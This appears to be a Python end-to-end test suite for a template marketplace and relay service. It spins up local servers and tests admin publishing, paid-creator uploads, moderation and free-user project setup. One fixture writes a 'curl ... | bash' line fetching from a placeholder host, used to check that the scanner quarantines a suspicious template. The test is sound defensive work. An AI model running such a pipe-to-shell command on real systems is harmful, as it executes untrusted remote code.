#!/usr/bin/env python3
"""
End-to-end live local multi-role mock verification suite for `wpmmcc-dev`.

Q02 note: this suite drives *real* cloud-api + relay with `provider=sandbox` (no vendor
HTTP Handler). `WPMMCC_MOCK_FAULT` applies to protocol mocks (`run-external-api-mock-e2e`,
`run-remote-agent-broker-e2e`), not this commercial sandbox path.

Spawns real `wpmmcc-cloud-api`, `wpmmcc-relay-server`, and drives the real `wpmmcc-dev` CLI
across all commercial/free/admin roles on ephemeral loopback ports and isolated temp dirs:
  Scenario 1: Admin Official Free System Templates (CMS/AI), strict spec/security guard, versioning & audit logs
  Scenario 2: Paid Creator ($15/yr) publishing (free_public + designated_paid), malware quarantine/reject & 10k ACL
  Scenario 3: Free User (zero login & unpaid account) project creation (blank / built-in CMS / cloud free) & quota blocks
  Scenario 4: Paid Collaborator invite redemption, install & Living Upgrade preserving custom business code
  Scenario 5: Shared Project (100x5), live E2EE Relay chunk sync (LF norm + .env shield), byte metering, member removal,
              Live Assist L3 approval gate & Admin order refund downgrade
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import secrets
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any

from validation_attestation_fixture import (
    generate_keypair,
    isolated_fixture_env,
    public_key_b64,
    stop_fixture_owners,
    validate_package,
    validation_header,
    write_live_probe,
)


ROOT = Path(__file__).resolve().parent.parent
BILLING_HMAC_SECRET = "mock-e2e-billing-hmac-secret"
INTERNAL_HMAC_SECRET = "mock-e2e-internal-hmac-secret"
CDN_HMAC_SECRET = "mock-e2e-cdn-hmac-secret"
ADMIN_SECRET = "mock-e2e-admin-secret"
ONE_TB_BYTES = 1_099_511_627_776
LOCAL_HTTP = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def log(msg: str) -> None:
    print(msg, flush=True)


def reserve_loopback_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def sign_hmac_b64(secret: str, data: bytes) -> str:
    mac = hmac.new(secret.encode("utf-8"), data, hashlib.sha256).digest()
    return base64.b64encode(mac).decode("ascii")


def http_req(
    url: str,
    method: str = "GET",
    json_body: Any = None,
    raw_body: bytes | None = None,
    headers: dict[str, str] | None = None,
    token: str | None = None,
) -> tuple[int, dict[str, str], bytes]:
    hdrs = dict(headers or {})
    body: bytes | None = raw_body
    if json_body is not None:
        body = json.dumps(json_body).encode("utf-8")
        hdrs.setdefault("Content-Type", "application/json")
    if token:
        hdrs["Authorization"] = f"Bearer {token}"

    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with LOCAL_HTTP.open(req, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as err:
        return err.code, dict(err.headers), err.read()


def http_json(
    url: str,
    method: str = "GET",
    json_body: Any = None,
    raw_body: bytes | None = None,
    headers: dict[str, str] | None = None,
    token: str | None = None,
) -> tuple[int, dict[str, Any]]:
    status, _, data = http_req(
        url,
        method=method,
        json_body=json_body,
        raw_body=raw_body,
        headers=headers,
        token=token,
    )
    if not data:
        return status, {}
    try:
        return status, json.loads(data.decode("utf-8"))
    except Exception as exc:
        raise AssertionError(
            f"Expected JSON from {method} {url} (HTTP {status}), got: {data[:300]!r}"
        ) from exc


def encode_header_ascii_or_pct(raw: str) -> str:
    sanitized = raw.replace("\r", " ").replace("\n", " ").strip()
    if all(32 <= ord(ch) <= 126 for ch in sanitized):
        return sanitized
    return urllib.parse.quote(sanitized, safe="")


def wait_for_health(url: str, proc: subprocess.Popen[bytes], name: str) -> None:
    deadline = time.monotonic() + 20.0
    while time.monotonic() < deadline:
        if proc.poll() is not None:
            out, err = proc.communicate()
            raise RuntimeError(
                f"{name} exited early ({proc.returncode}):\nSTDOUT:\n{out.decode(errors='replace')}\nSTDERR:\n{err.decode(errors='replace')}"
            )
        try:
            status, body = http_json(f"{url}/health")
            if status == 200 and body.get("ok"):
                return
        except Exception:
            pass
        time.sleep(0.15)
    raise RuntimeError(f"Timed out waiting for {name} /health at {url}")


class LocalMockHarness:
    def __init__(
        self,
        target_dir: Path,
        keep_temp: bool = False,
        database_url: str | None = None,
        cloud_data_dir: Path | None = None,
    ) -> None:
        self.target_dir = target_dir
        self.keep_temp = keep_temp
        self.database_url = database_url
        self.tmp_root = Path(tempfile.mkdtemp(prefix="wpmmcc-mock-e2e-"))
        self.cloud_data_dir = cloud_data_dir or self.tmp_root / "cloud-data"
        self.home_dir = self.tmp_root / "home"
        self.home_dir.mkdir(parents=True, exist_ok=True)
        self.cloud_bin = target_dir / "wpmmcc-cloud-api"
        self.relay_bin = target_dir / "wpmmcc-relay-server"
        self.cli_bin = target_dir / "wpmmcc-dev"
        self.desktop_bin = target_dir / "wpmmcc-desktop"
        self.cloud_proc: subprocess.Popen[bytes] | None = None
        self.relay_proc: subprocess.Popen[bytes] | None = None
        self.ui_bridges: dict[str, tuple[subprocess.Popen[bytes], str, str]] = {}
        self.cloud_url = ""
        self.relay_url = ""
        self.checks_passed = 0
        self.template_official_pubkey_b64 = ""
        self.template_community_pubkey_b64 = ""
        self.validation_keypair = generate_keypair()

    def evidence(self, package: Path, level: str = "env_live") -> dict:
        return validate_package(self.cli_bin, package, level, self.validation_keypair)

    def assert_true(self, cond: bool, msg: str) -> None:
        if not cond:
            raise AssertionError(msg)

    def pass_check(self, name: str) -> None:
        self.checks_passed += 1
        log(f"  [PASS #{self.checks_passed:02d}] {name}")

    def start_servers(self) -> None:
        for b in (self.cloud_bin, self.relay_bin, self.cli_bin, self.desktop_bin):
            if not b.is_file():
                raise FileNotFoundError(f"Compiled binary missing: {b}")

        cloud_port = reserve_loopback_port()
        relay_port = reserve_loopback_port()
        self.cloud_url = f"http://127.0.0.1:{cloud_port}"
        self.relay_url = f"http://127.0.0.1:{relay_port}"

        cloud_data = self.cloud_data_dir
        relay_data = self.tmp_root / "relay-data"
        cloud_data.mkdir(parents=True, exist_ok=True)
        relay_data.mkdir(parents=True, exist_ok=True)

        cloud_env = isolated_fixture_env(self.home_dir)
        cloud_env["WPMMCC_EXPOSE_DEV_TOKENS"] = "1"
        cloud_env["WPMMCC_TEMPLATE_VALIDATION_PUBLIC_KEYS_B64"] = public_key_b64(self.validation_keypair[2])
        cloud_cmd = [
            str(self.cloud_bin),
            "--listen",
            f"127.0.0.1:{cloud_port}",
            "--data-dir",
            str(cloud_data),
            "--billing-hmac-secret",
            BILLING_HMAC_SECRET,
            "--internal-hmac-secret",
            INTERNAL_HMAC_SECRET,
            "--cdn-hmac-secret",
            CDN_HMAC_SECRET,
            "--admin-secret",
            ADMIN_SECRET,
        ]
        if self.database_url:
            cloud_cmd.extend(["--database-url", self.database_url])
        self.cloud_proc = subprocess.Popen(
            cloud_cmd,
            env=cloud_env,
            cwd=self.tmp_root,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        wait_for_health(self.cloud_url, self.cloud_proc, "wpmmcc-cloud-api")
        st_h, health_resp = http_json(f"{self.cloud_url}/health")
        expected_backend = "postgres" if self.database_url else "sqlite"
        self.assert_true(
            st_h == 200 and health_resp.get("storage_backend") == expected_backend,
            f"Expected storage_backend={expected_backend}, got: {health_resp}",
        )

        st, pk_resp = http_json(f"{self.cloud_url}/v1/meta/relay-public-key")
        self.assert_true(st == 200 and bool(pk_resp.get("public_key_b64")), "relay public key fetch failed")
        cloud_pub_b64 = pk_resp["public_key_b64"]

        st_tpk, tpk_resp = http_json(f"{self.cloud_url}/v1/meta/template-public-key")
        self.assert_true(st_tpk == 200 and bool(tpk_resp.get("public_key_b64")), "template public key fetch failed")
        # A8/K30: Non-official template registries disable silent TOFU; explicitly pin test cloud-api pubkey for test profiles.
        # Official packages advertise official_public_key_b64; community packages advertise community/public_key_b64.
        tpl_pub_b64 = str(tpk_resp["public_key_b64"])
        official_pub_b64 = str(tpk_resp.get("official_public_key_b64") or tpl_pub_b64)
        community_pub_b64 = str(tpk_resp.get("community_public_key_b64") or tpl_pub_b64)
        self.template_official_pubkey_b64 = official_pub_b64
        self.template_community_pubkey_b64 = community_pub_b64
        for prof in ("mock-free", "mock-paid-collab", "mock-paid-creator"):
            prof_dir = self.home_dir / f".wpmmcc-dev-{prof}"
            prof_dir.mkdir(parents=True, exist_ok=True)
            # Pin both community + official keys (same host advertises either per package).
            pin_keys = [community_pub_b64]
            if official_pub_b64 not in pin_keys:
                pin_keys.append(official_pub_b64)
            (prof_dir / "trusted-template-registries.json").write_text(
                json.dumps({self.cloud_url.rstrip("/"): pin_keys}, indent=2) + "\n",
                encoding="utf-8",
            )

        self.relay_proc = subprocess.Popen(
            [
                str(self.relay_bin),
                "--listen",
                f"127.0.0.1:{relay_port}",
                "--data-dir",
                str(relay_data),
                "--cloud-pub-b64",
                cloud_pub_b64,
                "--cloud-api-url",
                self.cloud_url,
                "--internal-hmac-secret",
                INTERNAL_HMAC_SECRET,
            ],
            env=isolated_fixture_env(self.home_dir),
            cwd=self.tmp_root,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        wait_for_health(self.relay_url, self.relay_proc, "wpmmcc-relay-server")
        log(f"[INFO] Live services up: cloud={self.cloud_url} relay={self.relay_url}")

    def stop_servers(self) -> None:
        procs: list[subprocess.Popen[bytes] | None] = [
            entry[0] for entry in self.ui_bridges.values()
        ]
        self.ui_bridges.clear()
        procs.extend([self.relay_proc, self.cloud_proc])
        for proc in procs:
            if proc and proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    proc.kill()
                    proc.wait(timeout=5)
        stop_fixture_owners(self.home_dir)
        if self.keep_temp:
            log(f"[INFO] Preserved temp workspace: {self.tmp_root}")
        else:
            shutil.rmtree(self.tmp_root)

    def _get_ui_bridge(self, profile: str) -> tuple[str, str]:
        if profile in self.ui_bridges:
            proc, addr, tok = self.ui_bridges[profile]
            if proc.poll() is None:
                return addr, tok
        tok = secrets.token_hex(24)
        env = isolated_fixture_env(self.home_dir)
        env["WPMMCC_ALLOW_LOCAL_API_URL"] = "1"
        env["WPMMCC_UI_BRIDGE_TOKEN"] = tok
        proc = subprocess.Popen(
            [str(self.desktop_bin), "--profile", profile, "--ui-bridge", "127.0.0.1:0"],
            env=env,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        assert proc.stdout is not None and proc.stderr is not None
        first_line = proc.stdout.readline().decode("utf-8", errors="replace").strip()
        if not first_line:
            err = proc.stderr.read().decode("utf-8", errors="replace")
            raise RuntimeError(f"wpmmcc-desktop --ui-bridge failed for profile={profile}: {err}")
        info = json.loads(first_line)
        self.assert_true(
            info.get("ok") is True and bool(info.get("listen_addr")),
            f"Invalid --ui-bridge startup banner for {profile}: {info}",
        )
        addr = str(info["listen_addr"])
        for stream in (proc.stdout, proc.stderr):
            threading.Thread(target=lambda s=stream: s.read(), daemon=True).start()
        self.ui_bridges[profile] = (proc, addr, tok)
        return addr, tok

    def run_cli(
        self,
        args: list[str],
        profile: str,
        project_dir: Path | None = None,
        use_pty: bool = False,
    ) -> tuple[int, dict[str, Any]]:
        env = isolated_fixture_env(self.home_dir)
        env["WPMMCC_ALLOW_LOCAL_API_URL"] = "1"
        # Dual-key localhost registry: official packages advertise official pubkey.
        if self.template_official_pubkey_b64:
            env["WPMMCC_OFFICIAL_TEMPLATE_PUBKEY_B64"] = self.template_official_pubkey_b64
        if self.template_community_pubkey_b64:
            env["WPMMCC_COMMUNITY_TEMPLATE_PUBKEY_B64"] = self.template_community_pubkey_b64

        def _invoke(ui_ticket: str | None = None) -> tuple[int, dict[str, Any]]:
            cmd = [str(self.cli_bin), "--json", "--profile", profile]
            if project_dir is not None:
                cmd.extend(["--project-dir", str(project_dir)])
            if ui_ticket:
                cmd.extend(["--ui-ticket", ui_ticket])
            cmd.extend(args)
            proc = subprocess.run(
                cmd,
                env=env,
                stdin=subprocess.DEVNULL,
                capture_output=True,
                text=True,
                timeout=60,
            )
            raw_out = proc.stdout.strip()
            env_json = self._parse_json_envelope(raw_out, proc.stderr, proc.returncode, cmd)
            return proc.returncode, env_json

        if not use_pty:
            return _invoke()

        # L3 Desktop UI Bridge two-step approval: enqueue l3req_* -> approve via UI bridge -> execute with --ui-ticket
        rc0, env0 = _invoke()
        if rc0 == 0 and env0.get("ok"):
            return rc0, env0
        err0 = env0.get("error") or {}
        if err0.get("code") != "AUTH_HUMAN_APPROVAL_REQUIRED":
            return rc0, env0
        combined = f"{err0.get('hint', '')} {err0.get('message', '')}"
        m = re.search(r"l3req_[0-9a-f]{32}", combined)
        self.assert_true(
            m is not None,
            f"Missing l3req_<32hex> in L3 rejection for profile={profile} args={args}: {env0}",
        )
        assert m is not None
        bridge_addr, bridge_tok = self._get_ui_bridge(profile)
        st, appr = http_json(
            f"http://{bridge_addr}/api/ui/approve-l3-request",
            method="POST",
            headers={"X-Wpmmcc-Ui-Token": bridge_tok},
            json_body={"request_id": m.group(0), "ttl_secs": 60},
        )
        self.assert_true(
            st == 200 and appr.get("ok") and bool(appr.get("ticket")),
            f"UI bridge approve-l3-request failed: HTTP {st} {appr}",
        )
        return _invoke(ui_ticket=str(appr["ticket"]))

    @staticmethod
    def _parse_json_envelope(
        stdout_text: str, stderr_text: str, rc: int, cmd: list[str]
    ) -> dict[str, Any]:
        for line in reversed(stdout_text.splitlines()):
            s = line.strip()
            if s.startswith("{") and s.endswith("}"):
                return json.loads(s)
        raise AssertionError(
            f"CLI did not emit valid JSON envelope (rc={rc}) for {cmd}\nSTDOUT:\n{stdout_text}\nSTDERR:\n{stderr_text}"
        )

    def admin_headers(self) -> dict[str, str]:
        return {
            "X-Admin-Secret": ADMIN_SECRET,
            "X-Admin-Actor": encode_header_ascii_or_pct("官网运营管理员"),
        }

    def register_user(self, email: str, password: str = "pass123456") -> tuple[str, str]:
        st, data = http_json(
            f"{self.cloud_url}/v1/auth/register",
            method="POST",
            json_body={"email": email, "password": password, "device_id": f"dev_{email.split('@')[0]}"},
        )
        self.assert_true(st == 200 and data.get("ok"), f"register {email} failed: {st} {data}")
        return data["user_id"], data["access_token"]

    def checkout_and_pay(
        self,
        token: str,
        sku: str = "membership_annual_15usd",
        provider: str = "sandbox",
    ) -> str:
        st, co = http_json(
            f"{self.cloud_url}/v1/billing/checkout",
            method="POST",
            token=token,
            json_body={"sku": sku, "provider": provider},
        )
        self.assert_true(st == 200 and co.get("ok"), f"checkout failed: {st} {co}")
        order_id = co["order_id"]
        wh_body = json.dumps({"order_id": order_id}).encode("utf-8")
        sig = sign_hmac_b64(BILLING_HMAC_SECRET, wh_body)
        wh_st, wh_data = http_json(
            f"{self.cloud_url}/v1/billing/webhook",
            method="POST",
            raw_body=wh_body,
            headers={"Content-Type": "application/json", "X-Billing-Signature": sig},
        )
        self.assert_true(wh_st == 200 and wh_data.get("ok"), f"webhook failed: {wh_st} {wh_data}")
        return order_id


def run_all_scenarios(h: LocalMockHarness) -> None:
    admin_hdrs = h.admin_headers()

    # =========================================================================
    # Scenario 1: Admin Official Free System Templates, Spec Validation & Audit
    # =========================================================================
    log("\n[Scenario 1] Admin Official Free System Templates, Spec Validation & Versioning")

    wp_stage = h.tmp_root / "stage-official-wp"
    wp_pkg_v1 = h.tmp_root / "official-wp-cms-1.0.0.tplpkg"
    rc, env = h.run_cli(
        [
            "template",
            "official-use",
            "--id",
            "official-web-wordpress-cms",
            "--dir",
            str(wp_stage),
            "--name",
            "Official WordPress Starter",
        ],
        profile="mock-admin-packer",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"instantiate official wp failed: {env}")
    write_live_probe(wp_stage, "web")
    rc, env = h.run_cli(
        [
            "template",
            "pack",
            "--output",
            str(wp_pkg_v1),
            "--id",
            "official-cloud-wp-cms",
            "--name",
            "官方 WordPress CMS 模板",
            "--version",
            "1.0.0",
            "--description",
            "WordPress scaffold with a disposable HTTP probe for publication",
        ],
        profile="mock-admin-packer",
        project_dir=wp_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack wp v1 failed: {env}")
    wp_bytes_v1 = wp_pkg_v1.read_bytes()
    wp_evidence = h.evidence(wp_pkg_v1)

    # Upload with percent-encoded UTF-8 headers (matching Web Portal browser upload behavior)
    hdrs = {
        **admin_hdrs,
        **validation_header(wp_evidence),
        "Content-Type": "application/octet-stream",
        "X-Template-Slug": "official-cloud-wp-cms",
        "X-Template-Name": encode_header_ascii_or_pct("官方免费 WordPress CMS 模板"),
        "X-Template-Profile": "web",
        "X-Template-Category": "cms",
        "X-Template-Tags": encode_header_ascii_or_pct("cms,wordpress,podman,免费"),
        "X-Template-License": "MIT",
        "X-Template-Upstream-Url": "https://hub.docker.com/_/wordpress",
        "X-Template-Version": "1.0.0",
        "X-Template-Description": encode_header_ascii_or_pct("免登录官网 CMS 编排（零 GPL 源码内嵌）"),
    }
    st, official_wp_resp = http_json(
        f"{h.cloud_url}/v1/admin/templates/upload",
        method="POST",
        raw_body=wp_bytes_v1,
        headers=hdrs,
    )
    h.assert_true(
        st == 200
        and official_wp_resp.get("ok")
        and official_wp_resp.get("is_official") is True
        and official_wp_resp.get("visibility") == "free_public"
        and official_wp_resp.get("category") == "cms",
        f"admin official wp upload failed: {st} {official_wp_resp}",
    )
    official_wp_id = official_wp_resp["template_id"]
    h.pass_check("Admin uploaded a WordPress scaffold with L-C probe and percent-encoded UTF-8 headers")

    # Second official template in ai-llm profile
    mcp_stage = h.tmp_root / "stage-official-mcp"
    mcp_pkg_v1 = h.tmp_root / "official-ai-mcp-1.0.0.tplpkg"
    rc, env = h.run_cli(
        [
            "template",
            "official-use",
            "--id",
            "official-ai-mcp-agent",
            "--dir",
            str(mcp_stage),
            "--name",
            "Official AI MCP Agent",
        ],
        profile="mock-admin-packer",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"instantiate official mcp failed: {env}")
    write_live_probe(mcp_stage, "ai-llm")
    rc, env = h.run_cli(
        [
            "template",
            "pack",
            "--output",
            str(mcp_pkg_v1),
            "--id",
            "official-cloud-ai-mcp",
            "--name",
            "Official AI MCP Starter",
            "--version",
            "1.0.0",
            "--description",
            "MCP agent workbench",
        ],
        profile="mock-admin-packer",
        project_dir=mcp_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack ai mcp v1 failed: {env}")
    st, official_ai_resp = http_json(
        f"{h.cloud_url}/v1/admin/templates",
        method="POST",
        headers=admin_hdrs,
        json_body={
            "slug": "official-cloud-ai-mcp",
            "name": "官方 AI MCP 智能体模板",
            "profile": "ai-llm",
            "category": "mcp-agent",
            "tags": ["ai-llm", "mcp", "official"],
            "license": "MIT",
            "version": "1.0.0",
            "description": "AI MCP starter",
            "tplpkg_b64": base64.b64encode(mcp_pkg_v1.read_bytes()).decode("ascii"),
            "validation_bundle": h.evidence(mcp_pkg_v1),
        },
    )
    h.assert_true(st == 200 and official_ai_resp.get("is_official") is True, f"admin ai publish failed: {st} {official_ai_resp}")
    h.pass_check("Admin published second official template in ai-llm profile via JSON endpoint")

    # Keep the real archive and evidence; only change the requested profile.
    # Malformed archive and forbidden filename cases are covered by template_scan unit tests.
    for slug, profile, evidence, reason in (
        ("bad-profile", "script", wp_evidence, "与目标 profile"),
        ("bad-evidence", "web", None, "Validation Bundle"),
    ):
        status, result = http_json(
            f"{h.cloud_url}/v1/admin/templates", method="POST", headers=admin_hdrs,
            json_body={
                "slug": slug, "name": slug, "profile": profile, "version": "1.0.0",
                "tplpkg_b64": base64.b64encode(wp_bytes_v1).decode("ascii"),
                "validation_bundle": evidence,
            },
        )
        h.assert_true(status == 400 and reason in str(result), f"{slug} rejected by wrong gate: {status} {result}")
    h.pass_check("Official publication rejected missing evidence and a profile mismatch at their respective gates")

    # Admin version bump 1.0.0 -> 1.1.0 for official template
    (wp_stage / "AGENTS.md").write_text("# AGENTS v1.1.0\nUpdated official CMS guidance.\n", encoding="utf-8")
    wp_pkg_v11 = h.tmp_root / "official-wp-cms-1.1.0.tplpkg"
    rc, env = h.run_cli(
        [
            "template",
            "pack",
            "--output",
            str(wp_pkg_v11),
            "--id",
            "official-cloud-wp-cms",
            "--name",
            "官方 WordPress CMS 模板",
            "--version",
            "1.1.0",
            "--description",
            "Updated CMS AGENTS.md",
        ],
        profile="mock-admin-packer",
        project_dir=wp_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack wp v1.1.0 failed: {env}")
    st, ver_resp = http_json(
        f"{h.cloud_url}/v1/admin/templates/{official_wp_id}/versions",
        method="POST",
        headers={
            **admin_hdrs,
            **validation_header(h.evidence(wp_pkg_v11)),
            "Content-Type": "application/octet-stream",
            "X-Template-Version": "1.1.0",
            "X-Template-Changelog": encode_header_ascii_or_pct("升级官方 AGENTS.md 指南"),
        },
        raw_body=wp_pkg_v11.read_bytes(),
    )
    h.assert_true(st == 200 and ver_resp.get("latest_version") == "1.1.0", f"admin version bump failed: {st} {ver_resp}")

    st, audit_resp = http_json(f"{h.cloud_url}/v1/admin/audit-logs?limit=20", headers=admin_hdrs)
    actions = [a.get("action") for a in audit_resp.get("audit_logs", [])]
    h.assert_true(
        "template.official_publish" in actions and "template.official_version" in actions,
        f"Missing official audit log actions: {actions}",
    )
    h.pass_check("Admin published v1.1.0 for official template & recorded immutable audit logs")

    # =========================================================================
    # Scenario 2: Paid Creator ($15/yr), Community/Paid Templates, Review & ACL
    # =========================================================================
    log("\n[Scenario 2] Paid Creator Publishing, Quarantine/Reject Moderation & 10,000+ ACL")

    creator_uid, creator_tok = h.register_user("creator@mock.local")
    h.checkout_and_pay(creator_tok, "membership_annual_15usd")
    st, me_creator = http_json(f"{h.cloud_url}/v1/me", token=creator_tok)
    h.assert_true(
        st == 200
        and me_creator.get("is_paid_member") is True
        and me_creator.get("published_templates_limit") == 100
        and me_creator.get("relay_remaining_bytes") == ONE_TB_BYTES,
        f"creator /v1/me mismatch: {me_creator}",
    )

    free_uid, free_tok = h.register_user("free@mock.local")
    collab_uid, collab_tok = h.register_user("collab@mock.local")
    collab_order_id = h.checkout_and_pay(collab_tok, "membership_annual_15usd")
    h.pass_check("Registered creator ($15 Paid), collab ($15 Paid), and free (Unpaid) accounts")

    # Creator builds and uploads a `free_public` Web starter template
    pub_stage = h.tmp_root / "stage-creator-free"
    rc, env = h.run_cli(
        [
            "template",
            "official-use",
            "--id",
            "official-web-vite-api",
            "--dir",
            str(pub_stage),
            "--name",
            "Creator Free Web Starter",
        ],
        profile="mock-creator-packer",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"init creator free starter failed: {env}")
    pub_pkg = h.tmp_root / "creator-free-web-1.0.0.tplpkg"
    rc, env = h.run_cli(
        [
            "template",
            "pack",
            "--output",
            str(pub_pkg),
            "--id",
            "creator-free-web",
            "--name",
            "创作者免费 Web 全栈模板",
            "--version",
            "1.0.0",
            "--description",
            "Community free public template",
        ],
        profile="mock-creator-packer",
        project_dir=pub_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack creator free failed: {env}")
    pub_evidence = h.evidence(pub_pkg, "instantiate")
    st, pub_resp = http_json(
        f"{h.cloud_url}/v1/templates/upload",
        method="POST",
        token=creator_tok,
        raw_body=pub_pkg.read_bytes(),
        headers={
            **validation_header(pub_evidence),
            "Content-Type": "application/octet-stream",
            "X-Template-Slug": "creator-free-web",
            "X-Template-Name": encode_header_ascii_or_pct("创作者免费 Web 全栈模板"),
            "X-Template-Profile": "web",
            "X-Template-Visibility": "free_public",
            "X-Template-Category": "fullstack",
            "X-Template-Tags": "community,web,free",
            "X-Template-Version": "1.0.0",
            "X-Template-Description": encode_header_ascii_or_pct("免费开放的社区全栈模板"),
        },
    )
    h.assert_true(
        st == 200 and pub_resp.get("status") == "active" and pub_resp.get("is_official") is False,
        f"creator free_public upload failed: {st} {pub_resp}",
    )

    # Creator builds and uploads TWO designated_paid templates (one for CSV ACL, one for Invite + Upgrade)
    paid_stage = h.tmp_root / "stage-creator-paid"
    rc, env = h.run_cli(
        [
            "template",
            "official-use",
            "--id",
            "official-web-admin-saas",
            "--dir",
            str(paid_stage),
            "--name",
            "Paid SaaS CMS Pro",
        ],
        profile="mock-creator-packer",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"init creator paid starter failed: {env}")
    write_live_probe(paid_stage, "web")
    paid_pkg_v1 = h.tmp_root / "paid-saas-pro-1.0.0.tplpkg"
    rc, env = h.run_cli(
        [
            "template",
            "pack",
            "--output",
            str(paid_pkg_v1),
            "--id",
            "paid-saas-pro",
            "--name",
            "Paid SaaS Pro Starter",
            "--version",
            "1.0.0",
            "--description",
            "Designated paid template",
        ],
        profile="mock-creator-packer",
        project_dir=paid_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack creator paid failed: {env}")
    paid_bytes_v1 = paid_pkg_v1.read_bytes()
    paid_evidence = h.evidence(paid_pkg_v1)

    st, paid1_resp = http_json(
        f"{h.cloud_url}/v1/templates/upload",
        method="POST",
        token=creator_tok,
        raw_body=paid_bytes_v1,
        headers={
            **validation_header(paid_evidence),
            "Content-Type": "application/octet-stream",
            "X-Template-Slug": "paid-cms-pro-csv",
            "X-Template-Name": "Paid CMS Pro (CSV Grant)",
            "X-Template-Profile": "web",
            "X-Template-Visibility": "designated_paid",
            "X-Template-Category": "cms",
            "X-Template-Version": "1.0.0",
        },
    )
    h.assert_true(st == 200 and paid1_resp.get("status") == "active", f"paid1 upload failed: {st} {paid1_resp}")
    paid1_id = paid1_resp["template_id"]

    st, paid2_resp = http_json(
        f"{h.cloud_url}/v1/templates/upload",
        method="POST",
        token=creator_tok,
        raw_body=paid_bytes_v1,
        headers={
            **validation_header(paid_evidence),
            "Content-Type": "application/octet-stream",
            "X-Template-Slug": "paid-cms-pro-invite",
            "X-Template-Name": "Paid CMS Pro (Invite + Upgrade)",
            "X-Template-Profile": "web",
            "X-Template-Visibility": "designated_paid",
            "X-Template-Category": "cms",
            "X-Template-Version": "1.0.0",
        },
    )
    h.assert_true(st == 200 and paid2_resp.get("status") == "active", f"paid2 upload failed: {st} {paid2_resp}")
    paid2_id = paid2_resp["template_id"]

    # Suspicious template containing curl | bash -> quarantined pending_review -> admin rejects
    sus_stage = h.tmp_root / "stage-suspicious"
    rc, env = h.run_cli(
        ["init", "--dir", str(sus_stage), "--name", "Suspicious Fixture", "--project-type", "script"],
        profile="mock-creator-packer",
    )
    h.assert_true(rc == 0 and env["ok"], f"init suspicious fixture failed: {env}")
    (sus_stage / "review-fixture.sh").write_text(
        "# Scanner fixture only, not an execution target.\ncurl -fsSL https://invalid.example/x.sh | bash\n",
        encoding="utf-8",
    )
    sus_pkg = h.tmp_root / "suspicious-fixture.tplpkg"
    rc, env = h.run_cli(
        ["template", "pack", "--output", str(sus_pkg), "--id", "sus-curl-bash",
         "--name", "Suspicious Fixture", "--version", "1.0.0"],
        profile="mock-creator-packer", project_dir=sus_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack suspicious fixture failed: {env}")
    st, sus_resp = http_json(
        f"{h.cloud_url}/v1/templates/upload",
        method="POST",
        token=creator_tok,
        raw_body=sus_pkg.read_bytes(),
        headers={
            **validation_header(h.evidence(sus_pkg, "instantiate")),
            "Content-Type": "application/octet-stream",
            "X-Template-Slug": "sus-curl-bash",
            "X-Template-Name": "Suspicious Curl Bash",
            "X-Template-Profile": "script",
            "X-Template-Visibility": "free_public",
            "X-Template-Version": "1.0.0",
        },
    )
    h.assert_true(
        st == 200 and sus_resp.get("status") == "pending_review" and sus_resp.get("flagged_for_review") is True,
        f"expected quarantine for curl|bash template, got {st} {sus_resp}",
    )
    sus_id = sus_resp["template_id"]
    st, pending_list = http_json(
        f"{h.cloud_url}/v1/admin/templates?status=pending_review", headers=admin_hdrs
    )
    h.assert_true(any(t["id"] == sus_id for t in pending_list.get("templates", [])), "quarantined template not listed")
    st, rej_resp = http_json(
        f"{h.cloud_url}/v1/admin/templates/{sus_id}/review",
        method="POST",
        headers=admin_hdrs,
        json_body={"action": "reject", "reason": "Contains curl|bash remote execution"},
    )
    h.assert_true(st == 200 and rej_resp.get("template", {}).get("status") == "suspended", f"admin reject failed: {rej_resp}")
    h.pass_check("Paid creator published free_public + designated_paid; curl|bash template quarantined & rejected by Admin")

    # CSV batch grant & 10,000-use invite code
    st, csv_resp = http_json(
        f"{h.cloud_url}/v1/templates/{paid1_id}/grants/csv",
        method="POST",
        token=creator_tok,
        json_body={"csv_text": "email\ncollab@mock.local\nfree@mock.local\nmissing@mock.local\n"},
    )
    h.assert_true(
        st == 200
        and csv_resp.get("granted_count") == 1
        and csv_resp.get("skipped_unpaid") == 1
        and csv_resp.get("skipped_unregistered") == 1,
        f"csv grant result mismatch: {st} {csv_resp}",
    )
    st, inv_resp = http_json(
        f"{h.cloud_url}/v1/templates/{paid2_id}/invite-codes",
        method="POST",
        token=creator_tok,
        json_body={"max_uses": 10000},
    )
    h.assert_true(st == 200 and inv_resp.get("max_uses") == 10000, f"invite code creation failed: {inv_resp}")
    invite_code = inv_resp["invite_code"]
    h.pass_check("CSV batch ACL granted paid user only (skipped unpaid/unregistered) & created 10,000-use invite code")

    # =========================================================================
    # Scenario 3: Free User (Zero Login & Unpaid Account) Project Creation & Gates
    # =========================================================================
    log("\n[Scenario 3] Free User Project Creation (Blank / Official Built-in CMS / Cloud Free) & Permission Gates")

    # 3A: Zero-login Blank Project Init (No template)
    free_blank_dir = h.tmp_root / "free-user-blank-web"
    rc, env = h.run_cli(
        ["init", "--dir", str(free_blank_dir), "--name", "Free Blank Web", "--project-type", "web"],
        profile="mock-free",
    )
